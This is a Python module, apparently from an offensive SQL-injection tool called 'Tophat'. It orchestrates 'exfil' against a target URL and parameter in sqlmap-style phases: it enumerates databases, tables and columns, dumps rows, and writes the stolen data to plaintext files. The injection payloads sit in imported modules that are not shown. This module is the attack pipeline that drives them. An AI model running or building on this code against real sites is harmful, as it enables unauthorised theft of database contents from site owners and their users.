from __future__ import annotations

import json
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from .beustq import BeustqReport, run_beustq_pipeline
from .evidence import ATTRIBUTION, EvidenceStore
from .extract import ExtractReport, tophat_extract


@dataclass
class DumpPhase:
    phase: str
    ok: bool
    detail: str = ""


@dataclass
class DumpReport:
    """Native Tophat exfil — sqlmap-style phases (dbs → tables → columns → dump), no external binary."""
    ok: bool
    phases: list[DumpPhase] = field(default_factory=list)
    plaintext_paths: list[str] = field(default_factory=list)
    beustq: BeustqReport | None = None
    extract: ExtractReport | None = None


def _write_plain(dump_dir: Path | None, name: str, body: str) -> str | None:
    if not dump_dir:
        return None
    dump_dir.mkdir(parents=True, exist_ok=True)
    path = dump_dir / name
    path.write_text(body, encoding="utf-8", errors="replace")
    return str(path)


def run_tophat_dump_model(
    url: str,
    *,
    param: str,
    method: str = "GET",
    data: dict[str, str] | None = None,
    headers: dict[str, str] | None = None,
    json_template: dict[str, Any] | None = None,
    dbms_hint: str = "",
    proxy: str | None = None,
    store: EvidenceStore | None = None,
    dump_dir: Path | None = None,
    do_tables: bool = True,
    do_columns: bool = True,
    do_dump: bool = True,
    skip_beustq: bool = False,
    skip_extract: bool = False,
    dump_limit: int = 50,
) -> DumpReport:
    root = dump_dir or (store.root if store else None)
    report = DumpReport(ok=False)

    if not skip_beustq:
        bq = run_beustq_pipeline(
            url,
            param=param,
            method=method,
            data=data,
            headers=headers,
            json_template=json_template,
            proxy=proxy,
            store=store,
            dbms_hint=dbms_hint,
        )
        report.beustq = bq
        report.phases.append(DumpPhase("dbs", bool(bq.databases), ", ".join(bq.databases[:8]) or "—"))
        if do_tables:
            tbl_count = sum(len(v) for v in bq.tables.values())
            report.phases.append(DumpPhase("tables", tbl_count > 0, f"{tbl_count} tables"))
        if do_columns:
            col_count = sum(len(cols) for db in bq.columns.values() for cols in db.values())
            report.phases.append(DumpPhase("columns", col_count > 0, f"{col_count} columns"))
        if do_dump:
            row_count = sum(len(v) for v in bq.rows.values())
            report.phases.append(DumpPhase("dump", row_count > 0 or bq.dumpable, f"{row_count} row blobs"))
        if bq.dumpable:
            report.ok = True

    if not skip_extract:
        max_tables = 15 if do_tables else 0
        max_cols = 12 if do_columns else 0
        max_rows = min(max(dump_limit, 1), 50) if do_dump else 0
        ext = tophat_extract(
            url,
            param=param,
            method=method,
            data=data,
            headers=headers,
            json_template=json_template,
            dbms=dbms_hint,
            proxy=proxy,
            store=store,
            max_tables=max_tables,
            max_cols=max_cols,
            max_rows=max_rows,
        )
        report.extract = ext
        report.phases.append(
            DumpPhase("TophatExtract", ext.ok or bool(ext.tables), f"tables={len(ext.tables)} rows={sum(len(v) for v in ext.rows.values())}")
        )
        if ext.ok or ext.tables:
            report.ok = True

    merged_lines = [f"{ATTRIBUTION} · Tophat native dump model (no external sqlmap)"]
    for ph in report.phases:
        merged_lines.append(f"=== {ph.phase} ok={ph.ok} === {ph.detail}")
    if report.beustq:
        merged_lines.append("\n--- BEUSTQ JSON ---\n" + json.dumps(report.beustq.__dict__, indent=2, default=list))
    if report.extract:
        merged_lines.append("\n--- Extract notes ---\n" + "\n".join(report.extract.notes))

    p = _write_plain(root, "TOPHAT_MERGED_PLAINTEXT.txt", "\n".join(merged_lines))
    if p:
        report.plaintext_paths.append(p)
    summary = _write_plain(
        root,
        "TOPHAT_DUMP_SUMMARY.txt",
        "\n".join(f"{ph.phase}: ok={ph.ok} {ph.detail}" for ph in report.phases) + f"\n\noverall_ok={report.ok}\n",
    )
    if summary:
        report.plaintext_paths.append(summary)

    if store:
        store.record_plain(
            "TOPHAT_dump_manifest.txt",
            "engine=TophatDumpModel\nphases=" + ",".join(ph.phase for ph in report.phases) + f"\nok={report.ok}\n",
        )
    return report